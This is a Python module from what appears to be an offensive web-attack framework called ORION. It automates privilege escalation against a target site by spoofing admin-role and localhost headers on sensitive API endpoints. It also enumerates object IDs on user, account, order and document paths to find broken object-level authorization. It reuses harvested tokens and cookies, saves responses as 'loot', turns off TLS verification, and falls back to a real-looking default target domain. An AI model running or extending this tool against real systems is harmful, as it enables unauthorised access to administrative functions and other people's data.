#!/usr/bin/env python3
"""
ORION - PRIVILEGE ESCALATION & BOLA ENGINE v5.4
Module: PRIVILEGE_ESCALATOR
"""

from __future__ import annotations

import asyncio
import concurrent.futures
from datetime import datetime, timezone
import inspect
import json
import os
from pathlib import Path
from typing import Any

import httpx

try:
    from modules.transport import SecureTransport as _ExternalSecureTransport
except ImportError:
    _ExternalSecureTransport = None

try:
    from modules.loot_logger import save_session_loot
except ImportError:
    def save_session_loot(*args: Any, **kwargs: Any) -> None:
        return None

try:
    from modules.telemetry import stream_proof
except ImportError:
    def stream_proof(*args: Any, **kwargs: Any) -> None:
        return None


MODULE = "PRIVILEGE_ESCALATOR"
VERSION = "5.4"

FORBIDDEN_HEADER_NAMES = {"cookie", "set-cookie", "host", "content-length"}

PRIVILEGE_HEADERS: list[dict[str, str]] = [
    {"X-Role": "admin"},
    {"X-Admin": "true"},
    {"X-User-Id": "1"},
    {"Role": "Administrator"},
    # Identity metadata
    {"X-Authenticated-User": "admin"},
    {"X-Remote-User": "admin"},
    {"X-Auth-User": "admin"},
    {"X-Principal": "admin"},
    # Proxy metadata
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    # Authorization metadata
    {"X-Authenticated": "true"},
    {"X-Access-Level": "admin"},
    {"X-User-Role": "administrator"},
]

DEFAULT_SENSITIVE_ENDPOINTS: list[str] = [
    "/api/auth",
    "/api/auth/login",
    "/api/auth/logout",
    "/api/auth/session",
    "/api/admin",
    "/api/admin/settings",
    "/api/users",
    "/api/profile",
    "/api/dashboard",
    "/api/dashboard/stats",
    "/api/settings",
    "/admin",
]

BOLA_PATTERNS: list[str] = [
    "/api/users/",
    "/api/accounts/",
    "/api/orders/",
    "/api/documents/",
]


def _sanitize_headers(headers: dict[str, Any] | None) -> dict[str, str]:
    if not isinstance(headers, dict):
        return {}
    cleaned: dict[str, str] = {}
    for key, val in headers.items():
        if key is None or val is None:
            continue
        k = str(key).strip()
        if not k or k.lower() in FORBIDDEN_HEADER_NAMES:
            continue
        cleaned[k] = str(val)
    return cleaned


def _build_external_transport(
    target_url: str,
    verify_ssl: bool,
    timeout: float,
    max_concurrency: int = 5,
) -> Any:
    if _ExternalSecureTransport is None:
        return None
    sig = inspect.signature(_ExternalSecureTransport.__init__)
    params = sig.parameters
    accepts_kwargs = any(p.kind == inspect.Parameter.VAR_KEYWORD for p in params.values())

    candidates: dict[str, Any] = {
        "verify_ssl": verify_ssl,
        "verify": verify_ssl,
        "timeout": timeout,
        "max_concurrency": max_concurrency,
        "concurrency": max_concurrency,
    }
    kwargs: dict[str, Any] = {}
    for key, value in candidates.items():
        if key in params or accepts_kwargs:
            if key == "verify" and "verify_ssl" in params:
                continue
            if key == "concurrency" and "max_concurrency" in params:
                continue
            kwargs[key] = value
    try:
        return _ExternalSecureTransport(target_url, **kwargs)
    except TypeError:
        return _ExternalSecureTransport(target_url)


class _AsyncHttpFallbackTransport:
    """Fallback async HTTP transport using httpx.AsyncClient when modules.transport is absent."""

    def __init__(self, base_url: str, timeout: float = 10.0, verify_ssl: bool = False) -> None:
        self.base_url = base_url.rstrip("/")
        self._client = httpx.AsyncClient(
            verify=verify_ssl,
            follow_redirects=True,
            timeout=timeout,
        )

    async def __aenter__(self) -> "_AsyncHttpFallbackTransport":
        return self

    async def __aexit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        await self.close()

    async def get(self, path: str, headers: dict[str, str] | None = None) -> dict[str, Any]:
        clean_path = path if str(path).startswith("/") else f"/{path}"
        url = f"{self.base_url}{clean_path}"
        resp = await self._client.get(url, headers=_sanitize_headers(headers))
        return {
            "status_code": resp.status_code,
            "headers": dict(resp.headers),
            "text": resp.text,
        }

    async def close(self) -> None:
        if not self._client.is_closed:
            await self._client.aclose()


def _evidence_dir() -> Path:
    raw = (
        os.getenv("ORION_EVIDENCE_DIR")
        or os.getenv("NEXUS_EVIDENCE_DIR")
        or "orion_evidence"
    ).strip()
    path = Path(raw or "orion_evidence")
    path.mkdir(parents=True, exist_ok=True)
    return path


def _run_coro(coro: Any) -> Any:
    try:
        asyncio.get_running_loop()
    except RuntimeError:
        return asyncio.run(coro)
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(asyncio.run, coro).result()


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


class PrivilegeEscalator:
    def __init__(
        self,
        target_url: str,
        shared_context: dict[str, Any] | None = None,
        verify_ssl: bool = False,
        timeout: float = 10.0,
        concurrency: int = 5,
    ) -> None:
        raw = (target_url or "").strip()
        if "://" not in raw:
            raw = f"https://{raw}"
        self.target_url = raw.rstrip("/")
        self.shared_context = shared_context if isinstance(shared_context, dict) else {}
        self.verify_ssl = bool(verify_ssl)
        self.timeout = float(timeout)
        self.concurrency = max(1, min(int(concurrency), 20))
        self.endpoints = list(self.shared_context.get("endpoints") or DEFAULT_SENSITIVE_ENDPOINTS)
        self.findings: list[dict[str, Any]] = []
        self.errors: list[dict[str, Any]] = []
        self.transport: Any = None
        self.transport_mode: str = "fallback_httpx_async"
        self._semaphore = asyncio.Semaphore(self.concurrency)

    async def __aenter__(self) -> "PrivilegeEscalator":
        ext = _build_external_transport(
            self.target_url,
            verify_ssl=self.verify_ssl,
            timeout=self.timeout,
            max_concurrency=self.concurrency,
        )
        if ext is not None:
            self.transport = ext
            self.transport_mode = "modules.transport.SecureTransport"
            if hasattr(self.transport, "__aenter__") and callable(self.transport.__aenter__):
                await _maybe_await(self.transport.__aenter__())
        else:
            self.transport = _AsyncHttpFallbackTransport(
                self.target_url,
                timeout=self.timeout,
                verify_ssl=self.verify_ssl,
            )
            self.transport_mode = "fallback_httpx_async"
        return self

    async def __aexit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        if not self.transport:
            return
        if hasattr(self.transport, "__aexit__") and callable(self.transport.__aexit__):
            try:
                await _maybe_await(self.transport.__aexit__(exc_type, exc, tb))
                return
            except Exception:
                pass
        close_fn = getattr(self.transport, "close", None) or getattr(self.transport, "aclose", None)
        if callable(close_fn):
            try:
                await _maybe_await(close_fn())
            except Exception:
                pass

    async def _http_get(self, path: str, headers: dict[str, str] | None = None) -> tuple[int, str]:
        if not self.transport:
            return 0, ""

        req_headers = _sanitize_headers(headers)

        if hasattr(self.transport, "get") and callable(self.transport.get):
            res = await _maybe_await(self.transport.get(path, headers=req_headers))
            if res is None:
                return 0, ""
            if isinstance(res, dict):
                return int(res.get("status_code", 0) or 0), str(res.get("text") or "")
            return int(getattr(res, "status_code", 0) or 0), str(getattr(res, "text", "") or "")

        if hasattr(self.transport, "request") and callable(self.transport.request):
            try:
                raw_res = await _maybe_await(self.transport.request("GET", path, headers=req_headers))
            except TypeError:
                raw_res = await _maybe_await(self.transport.request("GET", path))
            if raw_res is None:
                return 0, ""
            if isinstance(raw_res, tuple) and len(raw_res) >= 3:
                return int(raw_res[0] or 0), str(raw_res[2] or "")
            if isinstance(raw_res, dict):
                return int(raw_res.get("status_code", 0) or 0), str(raw_res.get("text") or "")
            return int(getattr(raw_res, "status_code", 0) or 0), str(getattr(raw_res, "text", "") or "")

        return 0, ""

    @staticmethod
    def _is_html_or_spa_shell(body: str) -> bool:
        lower = (body or "").lower()
        return (
            'id="root"' in lower
            or 'id="__next"' in lower
            or "<html" in lower
            or "<!doctype html" in lower
        )

    async def record_finding(
        self,
        title: str,
        severity: str,
        endpoint: str,
        evidence: dict[str, Any],
    ) -> None:
        finding = {
            "module": MODULE,
            "title": title,
            "severity": severity,
            "endpoint": endpoint,
            "evidence": evidence,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        self.findings.append(finding)

        await _maybe_await(
            stream_proof(
                "PRIVILEGE_ESCALATION_BREACH",
                endpoint,
                finding,
                f"Privilege escalation confirmed: {title}",
                {"severity": severity},
            )
        )
        await _maybe_await(
            save_session_loot(
                target=self.target_url,
                endpoint=endpoint,
                finding_type="PRIVILEGE_ESCALATION_BREACH",
                status=evidence.get("status", 200),
                headers=_sanitize_headers(evidence.get("injected_headers")),
                body=evidence.get("sample", ""),
            )
        )

    def _get_injected_headers(self) -> dict[str, str]:
        headers: dict[str, str] = {}
        for source_key in ("headers", "active_headers"):
            src = self.shared_context.get(source_key) or {}
            if isinstance(src, dict):
                headers.update(_sanitize_headers(src))

        cookies = self.shared_context.get("cookies")
        if isinstance(cookies, dict) and cookies and not any(k.lower() == "cookie" for k in headers):
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())

        harvested_tokens = self.shared_context.get("harvested_tokens") or []
        if harvested_tokens and not any(k.lower() == "authorization" for k in headers):
            token = str(harvested_tokens[-1]).strip()
            if token:
                headers["Authorization"] = (
                    token if token.lower().startswith("bearer ") else f"Bearer {token}"
                )
        return headers

    async def test_header_spoofing(self, endpoint: str) -> None:
        async with self._semaphore:
            if not self.transport:
                return

            base_headers = self._get_injected_headers()
            try:
                base_status, _ = await self._http_get(endpoint, headers=base_headers)
                if base_status not in (401, 403, 404):
                    return

                for priv_header in PRIVILEGE_HEADERS:
                    test_headers = dict(base_headers)
                    test_headers.update(priv_header)

                    status_code, body = await self._http_get(endpoint, headers=test_headers)
                    if status_code == 200 and not self._is_html_or_spa_shell(body) and len(body.strip()) > 40:
                        await self.record_finding(
                            "Privilege Escalation via Header Spoofing",
                            "CRITICAL",
                            endpoint,
                            {
                                "injected_headers": priv_header,
                                "status": status_code,
                                "sample": body[:300],
                            },
                        )
                        break
            except Exception as exc:
                self.errors.append({"endpoint": endpoint, "error": f"{type(exc).__name__}: {exc}"})

    async def test_bola_idor(self) -> None:
        if not self.transport:
            return

        base_headers = self._get_injected_headers()
        for pattern in BOLA_PATTERNS:
            baseline_status, baseline_body = await self._http_get(f"{pattern}0", headers=base_headers)
            for uid in range(1, 15):
                endpoint = f"{pattern}{uid}"
                async with self._semaphore:
                    try:
                        status_code, body = await self._http_get(endpoint, headers=base_headers)
                        if (
                            status_code == 200
                            and not self._is_html_or_spa_shell(body)
                            and len(body.strip()) > 20
                            and "error" not in body.lower()
                            and not (baseline_status == 200 and body[:200] == baseline_body[:200])
                        ):
                            await self.record_finding(
                                "Broken Object Level Authorization (BOLA / IDOR)",
                                "HIGH",
                                endpoint,
                                {
                                    "resource_id": uid,
                                    "status": status_code,
                                    "sample": body[:200],
                                },
                            )
                    except Exception as exc:
                        self.errors.append({"endpoint": endpoint, "error": f"{type(exc).__name__}: {exc}"})

    async def run_async(self) -> dict[str, Any]:
        async with self:
            await asyncio.gather(*(self.test_header_spoofing(ep) for ep in self.endpoints))
            await self.test_bola_idor()

        report_path = _evidence_dir() / f"privesc_audit_{int(datetime.now(timezone.utc).timestamp())}.json"
        report_path.write_text(
            json.dumps(
                {
                    "module": MODULE,
                    "version": VERSION,
                    "transport_mode": self.transport_mode,
                    "findings": self.findings,
                    "errors": self.errors,
                },
                indent=4,
            ),
            encoding="utf-8",
        )
        return {
            "status": "completed",
            "module": MODULE,
            "version": VERSION,
            "transport_mode": self.transport_mode,
            "target": self.target_url,
            "report_path": str(report_path),
            "findings_count": len(self.findings),
            "errors_count": len(self.errors),
            "findings": self.findings,
        }


async def run_privilege_escalator(
    cognitive_operator: Any = None,
    target_url: str = "",
    shared_context: dict[str, Any] | None = None,
    **kwargs: Any,
) -> dict[str, Any]:
    default_target = (
        os.getenv("ORION_TARGET_URL")
        or os.getenv("NEXUS_TARGET_URL")
        or "https://cryptobytes.online"
    )
    resolved_target = (
        target_url
        or kwargs.get("target")
        or kwargs.get("target_url")
        or (cognitive_operator if isinstance(cognitive_operator, str) else "")
        or default_target
    )
    verify_ssl = bool(kwargs.get("verify_ssl", False))
    timeout = float(kwargs.get("timeout") or 10.0)
    concurrency = int(kwargs.get("concurrency") or 5)

    escalator = PrivilegeEscalator(
        resolved_target,
        shared_context=shared_context,
        verify_ssl=verify_ssl,
        timeout=timeout,
        concurrency=concurrency,
    )
    return await escalator.run_async()


def run(input_data: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = input_data if isinstance(input_data, dict) else {}
    target = str(
        payload.get("target")
        or payload.get("target_url")
        or payload.get("base_url")
        or ""
    ).strip()
    if not target:
        return {"status": "error", "module": MODULE, "error": "Missing target URL."}

    shared_context = dict(
        payload.get("shared_context")
        if isinstance(payload.get("shared_context"), dict)
        else {}
    )
    for key in ("endpoints", "cookies", "headers", "active_headers", "harvested_tokens"):
        if key not in shared_context and key in payload:
            shared_context[key] = payload[key]

    try:
        return _run_coro(
            run_privilege_escalator(
                target_url=target,
                shared_context=shared_context,
                verify_ssl=bool(payload.get("verify_ssl", False)),
                timeout=float(payload.get("timeout") or 10.0),
                concurrency=int(payload.get("concurrency") or 5),
            )
        )
    except Exception as exc:
        return {
            "status": "error",
            "module": MODULE,
            "version": VERSION,
            "target": target,
            "error": str(exc),
        }
